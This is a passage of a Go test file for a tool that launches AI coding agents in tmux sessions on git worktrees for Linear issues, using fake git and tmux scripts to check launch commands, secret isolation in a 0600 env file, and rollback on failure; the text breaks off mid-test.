package runtime

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"reflect"
	"strings"
	"testing"
	"time"

	"github.com/sushidev-team/lola/internal/agent"
	"github.com/sushidev-team/lola/internal/config"
	"github.com/sushidev-team/lola/internal/hook"
	"github.com/sushidev-team/lola/internal/linear"
	"github.com/sushidev-team/lola/internal/session"
	"github.com/sushidev-team/lola/internal/state"
	"github.com/sushidev-team/lola/internal/tmux"
	"github.com/sushidev-team/lola/internal/worktree"
)

// stripAxisStamps zeroes the axis timestamps a constructor stamps with
// time.Now (via withAgentState) so a returned session can DeepEqual a literal
// fixture; the axis VALUES themselves stay and are asserted.
func stripAxisStamps(s session.Session) session.Session {
	s.FirstSeen = time.Time{}
	s.AgentStateSince = time.Time{}
	s.DeliverySince = time.Time{}
	s.StatusSince = time.Time{}
	s.LastActivityAt = time.Time{}
	return s
}

// scriptBin installs a shell script standing in for a binary (git, tmux): it
// appends its argv (one line per invocation) to the returned log, then runs
// the caller-supplied `case "$*" in` bodies; unmatched invocations succeed
// silently. Pattern mirrors internal/tmux fake-bin helper and the
// worktree/tmux test fakes; no real git/tmux/claude is ever run.
func scriptBin(t *testing.T, name, cases string) (bin, argsLog string) {
	t.Helper()
	dir := t.TempDir()
	bin = filepath.Join(dir, name)
	argsLog = filepath.Join(dir, "args.log")
	script := "#!/bin/sh\n" +
		"echo \"$@\" >> \"" + argsLog + "\"\n" +
		"case \"$*\" in\n" + cases + "\nesac\nexit 0\n"
	if err := os.WriteFile(bin, []byte(script), 0o755); err != nil {
		t.Fatal(err)
	}
	return bin, argsLog
}

// loggedArgs returns the argv log, one invocation per line, or "" when the
// fake binary was never invoked.
func loggedArgs(t *testing.T, argsLog string) string {
	t.Helper()
	b, err := os.ReadFile(argsLog)
	if errors.Is(err, os.ErrNotExist) {
		return ""
	}
	if err != nil {
		t.Fatal(err)
	}
	return strings.TrimRight(string(b), "\n")
}

// fixture is one fully wired Native against fake git/tmux binaries. The fake
// git's `worktree add` actually creates the worktree directory containing a
// `.git` gitdir-pointer file (real `git worktree add` behavior), pointing at
// gitDir, which carries a commondir file back to commonDir — so the
// info/exclude resolution walks the same chain as against real git.
type fixture struct {
	n         *Native
	p         config.Project
	root      string // worktree root
	repo      string // project main checkout stand-in
	commonDir string // shared .git dir; info/exclude lands here
	gitLog    string
	tmuxLog   string
}

// newFixture builds the fixture. gitCases/tmuxCases are extra `case` bodies
// prepended before the defaults (first match wins in sh case... esac since
// each body exits).
func newFixture(t *testing.T, gitCases, tmuxCases string) *fixture {
	t.Helper()
	t.Setenv("LOLA_HOME", t.TempDir())
	root, repo := t.TempDir(), t.TempDir()

	meta := t.TempDir()
	commonDir := filepath.Join(meta, "gitmeta")
	gitDir := filepath.Join(commonDir, "worktrees", "wt")
	if err := os.MkdirAll(gitDir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(gitDir, "commondir"), []byte("../..\n"), 0o644); err != nil {
		t.Fatal(err)
	}

	addCase := `*"worktree add"*)
  case "$5" in
    -b) workdir="$7" ;;
    --track) workdir="$8" ;;
    *) workdir="$5" ;;
  esac
  mkdir -p "$workdir"
  printf 'gitdir: %s\n' "` + gitDir + `" > "$workdir/.git"
  exit 0
  ;;
*"rev-parse --verify --quiet refs/heads/"*)
  exit 1
  ;;`
	gitBin, gitLog := scriptBin(t, "git", gitCases+"\n"+addCase)
	tmuxBin, tmuxLog := scriptBin(t, "tmux", tmuxCases)

	p := config.Project{Name: "nori", Path: repo, Repo: "owner/nori", DefaultBranch: "main"}
	n := &Native{
		Cfg:       &config.Config{Projects: []config.Project{p}},
		WT:        &worktree.Manager{GitBin: gitBin, Root: root},
		Tmux:      &tmux.Client{Bin: tmuxBin},
		LolaBin:   "/usr/local/bin/lola",
		Home:      os.Getenv("LOLA_HOME"),
		ClaudeBin: "/usr/local/bin/claude",
	}
	return &fixture{n: n, p: p, root: root, repo: repo, commonDir: commonDir, gitLog: gitLog, tmuxLog: tmuxLog}
}

func issueENG42() linear.Issue {
	return linear.Issue{ID: "uuid-42", Identifier: "ENG-42", Title: "Fix login flow"}
}

func TestSpawnHappyPathFullSequence(t *testing.T) {
	f := newFixture(t, "", "")
	ctx := context.Background()

	got, err := f.n.Spawn(ctx, f.p, issueENG42(), "")
	if err != nil {
		t.Fatalf("Spawn: %v", err)
	}
	id := "lola-nori-eng-42"
	dir := filepath.Join(f.root, "nori", id)

	// Returned session for the store. A fresh spawn records its resolved agent
	// kind explicitly; with no [defaults].agent or per-project override the
	// fixture resolves to "claude" (the legacy default).
	want := session.Session{
		ID: id, Source: "native", Kind: session.KindLinear, Project: "nori", Issue: "ENG-42",
		Title:     "Fix login flow",
		IssueUUID: "uuid-42", Branch: "lola/eng-42", Repo: "owner/nori",
		Worktree: dir,
		TmuxName: id, Status: "working", Agent: "claude",
		AgentState: state.AgentStarting, ContextKey: "eng-42",
	}
	if !reflect.DeepEqual(stripAxisStamps(got), want) {
		t.Errorf("session = %+v\nwant      %+v", got, want)
	}

	// Full git sequence: branch-collision probe (attempt 1 is free), then
	// create off origin/main on the derived branch.
	wantGit := strings.Join([]string{
		"-C " + f.repo + " rev-parse --verify --quiet refs/heads/lola/eng-42",
		"-C " + f.repo + " rev-parse --verify --quiet refs/remotes/origin/main",
		"-C " + f.repo + " worktree add -b lola/eng-42 " + dir + " origin/main",
	}, "\n")
	if gotGit := loggedArgs(t, f.gitLog); gotGit != wantGit {
		t.Errorf("git calls:\n%s\nwant:\n%s", gotGit, wantGit)
	}

	// prompt.md: full briefing incl. identifier, title, Linear-fetch note,
	// branch, PR target, never-merge rule.
	prompt, err := os.ReadFile(filepath.Join(dir, ".lola", "prompt.md"))
	if err != nil {
		t.Fatalf("prompt.md: %v", err)
	}
	for _, must := range []string{
		"ENG-42", "Fix login flow",
		"description and all comments — from Linear",
		"`lola/eng-42`",
		"pull request against `main`",
		"Never merge",
	} {
		if !strings.Contains(string(prompt), must) {
			t.Errorf("prompt.md missing %q:\n%s", must, prompt)
		}
	}

	// settings.json: exactly the hook wiring for LolaBin.
	settings, err := os.ReadFile(filepath.Join(dir, ".lola", "settings.json"))
	if err != nil {
		t.Fatalf("settings.json: %v", err)
	}
	if wantS := string(hook.SettingsJSON("/usr/local/bin/lola", resolvedTestPath(t, ContextDir(f.n.Home, "nori", "eng-42")))); string(settings) != wantS {
		t.Errorf("settings.json = %s\nwant %s", settings, wantS)
	}

	// .lola/ is excluded via the COMMON git dir's info/exclude (resolved
	// through the gitdir pointer + commondir), never the repo's .gitignore.
	exclude, err := os.ReadFile(filepath.Join(f.commonDir, "info", "exclude"))
	if err != nil {
		t.Fatalf("info/exclude: %v", err)
	}
	if string(exclude) != ".lola/\n" {
		t.Errorf("info/exclude = %q, want %q", exclude, ".lola/\n")
	}

	// tmux: one new-session, detached, named id, cwd = worktree, running a
	// single shell command that sources the 0600 .lola/env (which exports
	// LOLA_SESSION and any secret) and execs claude with the generated settings
	// and the short read-the-prompt argv. Nothing secret is on argv.
	// The lola-owned scroll defaults FIRST (tmux reads history-limit when the pane
	// is created, so it only counts before new-session; mouse is written in both
	// states so [tmux].mouse is the whole truth about it), then one detached
	// new-session, then the best-effort per-session chrome on the SAME isolated
	// "-L lola" server. The DEFAULT chrome hides tmux's status bar
	// — lola's own surfaces render the issue/status header above the terminal —
	// so nothing but "status off" is sent; the branding path is covered by
	// TestSpawnAppliesConfiguredChrome, which opts the bar back on. No custom
	// detach key is configured on this fixture.
	wantTmux := strings.Join([]string{
		"-L lola set-option -g history-limit 10000",
		"-L lola set-option -g mouse off",
		"-L lola new-session -d -s " + id + " -c " + dir +
			" exec sh -c 'set -a; . ./.lola/env; set +a; exec /usr/local/bin/claude --settings .lola/settings.json" +
			` '\''You are lola session ` + id + `. Read .lola/prompt.md in the current directory first; it contains your task briefing.'\'''`,
		"-L lola set-option -t =" + id + ": status off",
	}, "\n")
	if gotTmux := loggedArgs(t, f.tmuxLog); gotTmux != wantTmux {
		t.Errorf("tmux calls:\n%s\nwant:\n%s", gotTmux, wantTmux)
	}

	// .lola/env is 0600 and carries LOLA_SESSION (no LinearKey provider on this
	// fixture, so no LINEAR_API_KEY line).
	assertMode(t, filepath.Join(dir, ".lola", "env"), 0o600)
	env := readFile(t, filepath.Join(dir, ".lola", "env"))
	if !strings.Contains(env, "LOLA_SESSION="+id+"\n") {
		t.Errorf(".lola/env missing LOLA_SESSION:\n%s", env)
	}
	if strings.Contains(env, "LINEAR_API_KEY") {
		t.Errorf(".lola/env must have no key line without a provider:\n%s", env)
	}
}

// assertMode fails unless path exists with exactly the given permission bits.
func assertMode(t *testing.T, path string, want os.FileMode) {
	t.Helper()
	fi, err := os.Stat(path)
	if err != nil {
		t.Fatalf("stat %s: %v", path, err)
	}
	if fi.Mode().Perm() != want {
		t.Errorf("%s mode = %o, want %o", path, fi.Mode().Perm(), want)
	}
}

// assertAbsent fails unless path does not exist. Uses Lstat so a dangling
// symlink still counts as present (a leaked artifact, not absence).
func assertAbsent(t *testing.T, path string) {
	t.Helper()
	if _, err := os.Lstat(path); !os.IsNotExist(err) {
		t.Errorf("%s must not exist (err=%v)", path, err)
	}
}

// readFile reads path or fails the test.
func readFile(t *testing.T, path string) string {
	t.Helper()
	b, err := os.ReadFile(path)
	if err != nil {
		t.Fatalf("read %s: %v", path, err)
	}
	return string(b)
}

func TestLocalWorkLaunchExcludesLinearCredentials(t *testing.T) {
	f := newFixture(t, "", "")
	f.n.Cfg.Linear.APIKeyEnv = "LOLA_TRACKER"
	f.n.Cfg.LinearAgent.ClientSecretEnv = "CUSTOM_CLIENT_SECRET"
	f.n.Cfg.LinearAgent.WebhookSecretEnv = "CUSTOM_WEBHOOK"
	t.Setenv("CUSTOM_CLIENT_SECRET", "secret-client")
	t.Setenv("CUSTOM_WEBHOOK", "secret-webhook")
	f.n.LinearKey = func() string { t.Fatal("resolved Linear credentials for local work"); return "" }
	t.Setenv("LOLA_TRACKER", "secret-ambient")
	t.Setenv("LINEAR_API_KEY", "secret-ambient")
	f.p.Env = map[string]string{"CUSTOM_CLIENT_SECRET": "secret-client", "CUSTOM_WEBHOOK": "secret-webhook", "LOLA_TRACKER": "secret-custom", "LINEAR_API_KEY": "secret-explicit", "NORMAL": "kept"}
	const check = `test -z "$LOLA_TRACKER$LINEAR_API_KEY$CUSTOM_CLIENT_SECRET$CUSTOM_WEBHOOK" && test "$NORMAL" = kept`
	f.p.PostCreate = []string{check}
	s, err := f.n.OpenManualAgent(WithoutLinear(context.Background()), f.p, "lola-nori-open-test", "test", "main", "Do local work.", "")
	if err != nil {
		t.Fatal(err)
	}
	if !s.WithoutLinear {
		t.Fatal("missing isolation flag")
	}
	env := readFile(t, filepath.Join(s.Worktree, ".lola", "env"))
	if strings.Contains(env, "secret") {
		t.Fatal("local env contains a tracker key")
	}
	cmd := exec.Command("sh", "-c", "set -a; . ./.lola/env; set +a; "+check)
	cmd.Dir = s.Worktree
	if err := cmd.Run(); err != nil {
		t.Fatalf("tmux environment not scrubbed: %v", err)
	}
	if f.n.LinearKey == nil || f.p.Env["LINEAR_API_KEY"] != "secret-explicit" {
		t.Fatal("local launch mutated shared config")
	}
	if f.n.withoutLinear().sandboxCredential("LOLA_TRACKER") != "" {
		t.Fatal("sandbox credential refresh bypassed isolation")
	}
}

// TestSpawnForwardsLinearKeyViaEnvFileNotArgv is the secret-safety guarantee:
// the resolved Linear key lands in the 0600 .lola/env file and NEVER in the
// tmux new-session argv — neither the key value nor the string "LINEAR_API_KEY".
func TestSpawnForwardsLinearKeyViaEnvFileNotArgv(t *testing.T) {
	f := newFixture(t, "", "")
	const secret = "lin_api_sup3r-s3cret/value"
	f.n.LinearKey = func() string { return secret }

	if _, err := f.n.Spawn(context.Background(), f.p, issueENG42(), ""); err != nil {
		t.Fatalf("Spawn: %v", err)
	}
	dir := filepath.Join(f.root, "nori", "lola-nori-eng-42")

	assertMode(t, filepath.Join(dir, ".lola", "env"), 0o600)
	env := readFile(t, filepath.Join(dir, ".lola", "env"))
	if !strings.Contains(env, "LINEAR_API_KEY="+secret+"\n") {
		t.Errorf(".lola/env must carry the key:\n%s", env)
	}
	if !strings.Contains(env, "LOLA_SESSION=lola-nori-eng-42\n") {
		t.Errorf(".lola/env must carry LOLA_SESSION:\n%s", env)
	}

	// The tmux launch argv must leak neither the key nor the var name.
	tmuxCalls := loggedArgs(t, f.tmuxLog)
	if strings.Contains(tmuxCalls, secret) {
		t.Errorf("SECRET LEAK: key value appears in tmux argv:\n%s", tmuxCalls)
	}
	if strings.Contains(tmuxCalls, "LINEAR_API_KEY") {
		t.Errorf("tmux argv must not name LINEAR_API_KEY:\n%s", tmuxCalls)
	}
	if !strings.Contains(tmuxCalls, "set -a; . ./.lola/env; set +a; exec /usr/local/bin/claude") {
		t.Errorf("launch must source ./.lola/env and exec claude:\n%s", tmuxCalls)
	}
}

// TestSpawnNoLinearKeyOmitsKeyLine: an empty provider (or none) yields no
// LINEAR_API_KEY line, and the session still launches.
func TestSpawnNoLinearKeyOmitsKeyLine(t *testing.T) {
	f := newFixture(t, "", "")
	f.n.LinearKey = func() string { return "" } // resolvable but unavailable

	if _, err := f.n.Spawn(context.Background(), f.p, issueENG42(), ""); err != nil {
		t.Fatalf("Spawn: %v", err)
	}
	dir := filepath.Join(f.root, "nori", "lola-nori-eng-42")
	env := readFile(t, filepath.Join(dir, ".lola", "env"))
	if strings.Contains(env, "LINEAR_API_KEY") {
		t.Errorf(".lola/env must omit the key line when the provider returns empty:\n%s", env)
	}
	if !strings.Contains(loggedArgs(t, f.tmuxLog), "new-session -d -s lola-nori-eng-42") {
		t.Errorf("session must still launch without a key:\n%s", loggedArgs(t, f.tmuxLog))
	}
}

// TestSpawnProjectEnvLandsInEnvFileNotArgv: [[project]].env pairs are written
// (0600, sorted) to .lola/env, not the tmux argv.
func TestSpawnProjectEnvLandsInEnvFileNotArgv(t *testing.T) {
	f := newFixture(t, "", "")
	f.p.Env = map[string]string{"APP_ENV": "local dev", "B_VAR": "plain"}

	if _, err := f.n.Spawn(context.Background(), f.p, issueENG42(), ""); err != nil {
		t.Fatalf("Spawn: %v", err)
	}
	dir := filepath.Join(f.root, "nori", "lola-nori-eng-42")
	assertMode(t, filepath.Join(dir, ".lola", "env"), 0o600)
	env := readFile(t, filepath.Join(dir, ".lola", "env"))
	if !strings.Contains(env, "APP_ENV='local dev'\n") || !strings.Contains(env, "B_VAR=plain\n") {
		t.Errorf(".lola/env must carry project env pairs:\n%s", env)
	}
	tmuxCalls := loggedArgs(t, f.tmuxLog)
	if strings.Contains(tmuxCalls, "APP_ENV") || strings.Contains(tmuxCalls, "B_VAR") {
		t.Errorf("project env must not appear on tmux argv:\n%s", tmuxCalls)
	}
}

// TestSpawnAppliesConfiguredChrome: the [tmux] config (custom detach key,
// mouse, status-right override) is projected into the per-session status bar on
// the isolated "-L lola" server after launch.
func TestSpawnAppliesConfiguredChrome(t *testing.T) {
	f := newFixture(t, "", "")
	f.n.Cfg.Tmux = config.TmuxConfig{DetachKey: "F12", Mouse: true, StatusRight: "custom", StatusBar: true}

	if _, err := f.n.Spawn(context.Background(), f.p, issueENG42(), ""); err != nil {
		t.Fatalf("Spawn: %v", err)
	}
	tmuxCalls := loggedArgs(t, f.tmuxLog)
	id := "lola-nori-eng-42"
	for _, want := range []string{
		"-L lola set-option -t =" + id + ": status-left LOLA | ENG-42",
		"-L lola set-option -t =" + id + ": status-right custom | detach F12",
		"-L lola set-option -t =" + id + ": mouse on",
		"-L lola bind-key -n F12 detach-client",
	} {
		if !strings.Contains(tmuxCalls, want) {
			t.Errorf("tmux calls missing %q:\n%s", want, tmuxCalls)
		}
	}
}

// TestSpawnChromeFailureIsAdvisoryOnly: a tmux styling failure never fails the
// spawn — the session is returned and the failure is only logged via Logf.
func TestSpawnChromeFailureIsAdvisoryOnly(t *testing.T) {
	f := newFixture(t, "", `*"set-option"*)
  echo boom >&2
  exit 1
  ;;`)
	var logged string
	f.n.Logf = func(format string, args ...any) { logged = fmt.Sprintf(format, args...) }

	got, err := f.n.Spawn(context.Background(), f.p, issueENG42(), "")
	if err != nil {
		t.Fatalf("Spawn must succeed despite chrome failure: %v", err)
	}
	if got.Status != "working" {
		t.Errorf("Status = %q, want %q", got.Status, "working")
	}
	if !strings.Contains(logged, "styling failed") {
		t.Errorf("chrome failure must be logged via Logf, got %q", logged)
	}
}

// TestSpawnPerAgentLaunchAndArtifacts is the core pluggable-agent coverage:
// each of the three kinds resolves to its own binary + launch args, writes its
// own lifecycle-callback artifact(s), records its kind on the returned session,
// and — codex — exports CODEX_HOME / — opencode — excludes .opencode/ from git.
// The claude path stays byte-identical to the legacy behavior (a claude spawn
// still writes .lola/settings.json and no CODEX_HOME).
func TestSpawnPerAgentLaunchAndArtifacts(t *testing.T) {
	// A deterministic Codex home for the launch environment assertions.
	userHome := t.TempDir()
	t.Setenv("CODEX_HOME", userHome)

	id := "lola-nori-eng-42"
	cases := []struct {
		name     string
		kind     agent.Kind
		execFrag string // substring the launch line must contain (binary + args)
	}{
		{"claude", agent.Claude, "exec /usr/local/bin/claude --settings .lola/settings.json "},
		{"codex", agent.Codex, "exec codex --add-dir "},
		{"opencode", agent.OpenCode, "exec opencode --prompt "},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			f := newFixture(t, "", "")
			f.n.Cfg.Defaults.Agent = string(c.kind)

			got, err := f.n.Spawn(context.Background(), f.p, issueENG42(), "")
			if err != nil {
				t.Fatalf("Spawn: %v", err)
			}
			dir := filepath.Join(f.root, "nori", id)

			// The session records its resolved kind.
			if got.Agent != string(c.kind) {
				t.Errorf("session.Agent = %q, want %q", got.Agent, c.kind)
			}

			// The launch line uses the right binary + args, and matches
			// launchCommand exactly (pinned per-kind in TestLaunchCommandPerAgent).
			tmuxCalls := loggedArgs(t, f.tmuxLog)
			if !strings.Contains(tmuxCalls, c.execFrag) {
				t.Errorf("launch line missing %q:\n%s", c.execFrag, tmuxCalls)
			}
			if !strings.Contains(tmuxCalls, f.n.launchCommand("", id, c.kind, false)) {
				t.Errorf("tmux launch line does not match launchCommand:\n%s", tmuxCalls)
			}

			// Per-kind callback artifact(s) and the negative space (no foreign
			// artifact leaks in).
			settings := filepath.Join(dir, ".lola", "settings.json")
			codexCfg := filepath.Join(dir, ".lola", "codex", "config.toml")
			plugin := filepath.Join(dir, ".opencode", "plugins", "lola-hook.js")
			switch c.kind {
			case agent.Claude:
				if got := readFile(t, settings); got != string(hook.SettingsJSON(f.n.LolaBin, resolvedTestPath(t, ContextDir(f.n.Home, "nori", "eng-42")))) {
					t.Errorf("settings.json = %s, want hook wiring", got)
				}
				assertAbsent(t, codexCfg)
				assertAbsent(t, filepath.Join(dir, ".opencode"))
			case agent.Codex:
				assertAbsent(t, codexCfg) // user configuration is read from its real home
				assertAbsent(t, settings) // no claude artifact for codex
			case agent.OpenCode:
				if got := readFile(t, plugin); got != string(agent.OpenCodePluginJS(f.n.LolaBin)) {
					t.Errorf("opencode plugin = %s, want OpenCodePluginJS", got)
				}
				assertMode(t, plugin, 0o600)
				assertAbsent(t, settings) // no claude artifact for opencode
			}

			// CODEX_HOME is exported for codex only, preserving the user home.
			env := readFile(t, filepath.Join(dir, ".lola", "env"))
			codexHome := userHome
			if c.kind == agent.Codex {
				want := "CODEX_HOME=" + shQuote(codexHome) + "\n"
				if !strings.Contains(env, want) {
					t.Errorf(".lola/env must export %q:\n%s", want, env)
				}
			} else if strings.Contains(env, "CODEX_HOME") {
				t.Errorf("%s session must not export CODEX_HOME:\n%s", c.kind, env)
			}
			// CODEX_HOME (a path) must never reach the tmux argv.
			if strings.Contains(tmuxCalls, "CODEX_HOME") {
				t.Errorf("CODEX_HOME must stay in the env file, not on argv:\n%s", tmuxCalls)
			}

			// .opencode/ is git-excluded for opencode only; .lola/ always is.
			exclude := readFile(t, filepath.Join(f.commonDir, "info", "exclude"))
			if !strings.Contains(exclude, ".lola/\n") {
				t.Errorf("info/exclude must always carry .lola/:\n%s", exclude)
			}
			if c.kind == agent.OpenCode {
				if !strings.Contains(exclude, ".opencode/\n") {
					t.Errorf("opencode session must exclude .opencode/:\n%s", exclude)
				}
			} else if strings.Contains(exclude, ".opencode/") {
				t.Errorf("%s session must not exclude .opencode/:\n%s", c.kind, exclude)
			}
		})
	}
}

// TestSpawnResolvesPerProjectAgentOverride proves Spawn resolves the kind
// through AgentForProject: a per-[[project]].agent override beats
// [defaults].agent, so the launch and the recorded kind follow the project.
func TestSpawnResolvesPerProjectAgentOverride(t *testing.T) {
	t.Setenv("CODEX_HOME", t.TempDir())
	f := newFixture(t, "", "")
	f.n.Cfg.Defaults.Agent = "claude"   // global default
	f.n.Cfg.Projects[0].Agent = "codex" // project override wins

	got, err := f.n.Spawn(context.Background(), f.p, issueENG42(), "")
	if err != nil {
		t.Fatalf("Spawn: %v", err)
	}
	if got.Agent != "codex" {
		t.Errorf("session.Agent = %q, want codex (project override)", got.Agent)
	}
	if !strings.Contains(loggedArgs(t, f.tmuxLog), "exec codex ") {
		t.Errorf("launch must use codex per the project override:\n%s", loggedArgs(t, f.tmuxLog))
	}
}

// A normal user config (including model/MCP) and authentication remain in their
// original home. Spawn neither copies nor overwrites them, and overrides notify
// only for the launched process.
func TestSpawnCodexUsesExistingUserHome(t *testing.T) {
	userHome := t.TempDir()
	configBody := "model = \"custom-model\"\nnotify = [\"old-notifier\"]\n[mcp_servers.example]\ncommand = \"example-mcp\"\n"
	for name, body := range map[string]string{"config.toml": configBody, "auth.json": `{"token":"x"}`} {
		if err := os.WriteFile(filepath.Join(userHome, name), []byte(body), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	t.Setenv("CODEX_HOME", userHome)
	f := newFixture(t, "", "")
	f.n.Cfg.Defaults.Agent = "codex"
	if _, err := f.n.Spawn(context.Background(), f.p, issueENG42(), ""); err != nil {
		t.Fatalf("Spawn: %v", err)
	}
	dir := filepath.Join(f.root, "nori", "lola-nori-eng-42")
	if got := readFile(t, filepath.Join(dir, ".lola", "env")); !strings.Contains(got, "CODEX_HOME="+shQuote(userHome)+"\n") {
		t.Error("spawn did not retain the user's Codex home")
	}
	if got := readFile(t, filepath.Join(userHome, "config.toml")); got != configBody {
		t.Error("spawn changed the user's Codex config")
	}
	assertAbsent(t, filepath.Join(dir, ".lola", "codex"))
	if !strings.Contains(loggedArgs(t, f.tmuxLog), "codex-notify") {
		t.Error("spawn must override notify for its own process")
	}
}

// An absent Codex login remains a valid spawn; normal CLI authentication errors
// are handled by the agent rather than inventing an incomplete private home.
func TestSpawnCodexWithoutAuthSourceStillSpawns(t *testing.T) {
	t.Setenv("CODEX_HOME", t.TempDir())
	f := newFixture(t, "", "")
	f.n.Cfg.Defaults.Agent = "codex"
	if _, err := f.n.Spawn(context.Background(), f.p, issueENG42(), ""); err != nil {
		t.Fatalf("Spawn must succeed without a codex login: %v", err)
	}
	assertAbsent(t, filepath.Join(f.root, "nori", "lola-nori-eng-42", ".lola", "codex"))
}

func TestSpawnUsesLinearBranchName(t *testing.T) {
	f := newFixture(t, "", "")
	issue := issueENG42()
	issue.BranchName = "feat/eng-42-login"

	got, err := f.n.Spawn(context.Background(), f.p, issue, "")
	if err != nil {
		t.Fatalf("Spawn: %v", err)
	}
	if got.Branch != "feat/eng-42-login" {
		t.Errorf("Branch = %q, want Linear's branch name", got.Branch)
	}
	if !strings.Contains(loggedArgs(t, f.gitLog), "worktree add -b feat/eng-42-login ") {
		t.Errorf("git calls:\n%s\nwant worktree add on Linear's branch", loggedArgs(t, f.gitLog))
	}
}

// A dead session's worktree is deliberately kept for inspection while
// reconcile re-queues its issue; the respawn must not collide with it forever
// (PLAN P2.9: branch `lola/<issue>-<n>`) — both session ID and branch get a
// retry suffix and the kept worktree stays untouched.
func TestSpawnSuffixesIDAndBranchWhenPreviousWorktreeKept(t *testing.T) {
	f := newFixture(t, "", "")
	kept := filepath.Join(f.root, "nori", "lola-nori-eng-42")
	if err := os.MkdirAll(kept, 0o755); err != nil {
		t.Fatal(err)
	}
	marker := filepath.Join(kept, "wip.go")
	if err := os.WriteFile(marker, []byte("package wip"), 0o644); err != nil {
		t.Fatal(err)
	}

	got, err := f.n.Spawn(context.Background(), f.p, issueENG42(), "")
	if err != nil {
		t.Fatalf("Spawn: %v", err)
	}
	if got.ID != "lola-nori-eng-42-r2" || got.Branch != "lola/eng-42-r2" || got.TmuxName != "lola-nori-eng-42-r2" {
		t.Errorf("session = %+v, want retry-suffixed ID/branch/tmux (-r2)", got)
	}
	dir := filepath.Join(f.root, "nori", "lola-nori-eng-42-r2")
	if !strings.Contains(loggedArgs(t, f.gitLog), "worktree add -b lola/eng-42-r2 "+dir) {
		t.Errorf("git calls:\n%s\nwant worktree add on the suffixed branch/dir", loggedArgs(t, f.gitLog))
	}
	if !strings.Contains(loggedArgs(t, f.tmuxLog), "new-session -d -s lola-nori-eng-42-r2") {
		t.Errorf("tmux calls:\n%s\nwant new-session under the suffixed name", loggedArgs(t, f.tmuxLog))
	}
	// The kept worktree was never touched.
	if _, statErr := os.Stat(marker); statErr != nil {
		t.Errorf("kept worktree must stay untouched: %v", statErr)
	}
}

// A branch surviving a manual `git worktree remove` must not wedge respawns
// either: the collision probe skips to the next suffix.
func TestSpawnSuffixesWhenBranchSurvives(t *testing.T) {
	f := newFixture(t, `*"rev-parse --verify --quiet refs/heads/lola/eng-42")
  exit 0
  ;;`, "")

	got, err := f.n.Spawn(context.Background(), f.p, issueENG42(), "")
	if err != nil {
		t.Fatalf("Spawn: %v", err)
	}
	if got.ID != "lola-nori-eng-42-r2" || got.Branch != "lola/eng-42-r2" {
		t.Errorf("session = %+v, want -r2 suffix (base branch survived)", got)
	}
}

func TestSpawnGivesUpAfterMaxAttempts(t *testing.T) {
	// Every branch probe reports the branch as existing: no slot is ever free.
	f := newFixture(t, `*"rev-parse --verify --quiet refs/heads/"*)
  exit 0
  ;;`, "")

	_, err := f.n.Spawn(context.Background(), f.p, issueENG42(), "")
	if err == nil {
		t.Fatal("Spawn: want error when no session slot is free, got nil")
	}
	if !strings.Contains(err.Error(), "no free session slot") {
		t.Errorf("error %q must name the exhausted slot search", err)
	}
	if strings.Contains(loggedArgs(t, f.gitLog), "worktree add") {
		t.Errorf("no worktree may be created when no slot is free; git calls:\n%s", loggedArgs(t, f.gitLog))
	}
}

func TestSpawnPrepareFailureRollsBackCleanWorktree(t *testing.T) {
	f := newFixture(t, "", "")
	f.p.PostCreate = []string{"echo boom >&2; exit 3"}

	_, err := f.n.Spawn(context.Background(), f.p, issueENG42(), "")
	if err == nil {
		t.Fatal("Spawn: want error from failing post_create, got nil")
	}
	if !strings.Contains(err.Error(), "boom") || !strings.Contains(err.Error(), "worktree rolled back") {
		t.Errorf("error %q must carry the cause and state the rollback outcome", err)
	}
	// No tmux session was ever created or touched.
	if gotTmux := loggedArgs(t, f.tmuxLog); gotTmux != "" {
		t.Errorf("tmux must never run on pre-launch failure; got:\n%s", gotTmux)
	}
	// Rollback removed worktree AND the freshly created branch (force=false:
	// the dirty check ran first).
	dir := filepath.Join(f.root, "nori", "lola-nori-eng-42")
	gitCalls := loggedArgs(t, f.gitLog)
	for _, must := range []string{
		"-C " + dir + " status --porcelain",
		"-C " + f.repo + " worktree remove " + dir,
		"-C " + f.repo + " branch -D lola/eng-42",
	} {
		if !strings.Contains(gitCalls, must) {
			t.Errorf("git calls missing %q:\n%s", must, gitCalls)
		}
	}
}

func TestSpawnRollbackKeepsDirtyWorktree(t *testing.T) {
	f := newFixture(t, `*"status --porcelain"*)
  echo " M main.go"
  exit 0
  ;;`, "")
	f.p.PostCreate = []string{"exit 3"}

	_, err := f.n.Spawn(context.Background(), f.p, issueENG42(), "")
	if err == nil {
		t.Fatal("Spawn: want error, got nil")
	}
	dir := filepath.Join(f.root, "nori", "lola-nori-eng-42")
	if !strings.Contains(err.Error(), "worktree kept at "+dir) {
		t.Errorf("error %q must say the dirty worktree was kept and where", err)
	}
	if !strings.Contains(err.Error(), worktree.ErrDirty.Error()) {
		t.Errorf("error %q must carry the dirty reason", err)
	}
	if strings.Contains(loggedArgs(t, f.gitLog), "worktree remove") {
		t.Errorf("a dirty worktree must never be removed; git calls:\n%s", loggedArgs(t, f.gitLog))
	}
	if _, statErr := os.Stat(dir); statErr != nil {
		t.Errorf("dirty worktree dir must stay on disk: %v", statErr)
	}
}

func TestSpawnTmuxFailureRollsBackWithoutSession(t *testing.T) {
	// new-session fails and the session never came up (has-session says no):
	// rollback must not attempt kill-session and must remove the worktree.
	f := newFixture(t, "", `*"new-session"*) exit 1 ;;
*"has-session"*) exit 1 ;;`)

	_, err := f.n.Spawn(context.Background(), f.p, issueENG42(), "")
	if err == nil {
		t.Fatal("Spawn: want error from tmux failure, got nil")
	}
	if !strings.Contains(err.Error(), "start tmux session") || !strings.Contains(err.Error(), "worktree rolled back") {
		t.Errorf("error %q must name the failing step and the rollback outcome", err)
	}
	tmuxCalls := loggedArgs(t, f.tmuxLog)
	if strings.Contains(tmuxCalls, "kill-session") {
		t.Errorf("must not kill a session that never came up; tmux calls:\n%s", tmuxCalls)
	}
	if !strings.Contains(loggedArgs(t, f.gitLog), "worktree remove") {
		t.Errorf("worktree must be rolled back; git calls:\n%s", loggedArgs(t, f.gitLog))
	}
}

func TestSpawnTmuxFailureKillsHalfCreatedSession(t *testing.T) {
	// new-session errors but the session exists (has-session succeeds):
	// rollback kills it, leaving no tmux session behind.
	f := newFixture(t, "", `*"new-session"*) exit 1 ;;`)

	_, err := f.n.Spawn(context.Background(), f.p, issueENG42(), "")
	if err == nil {
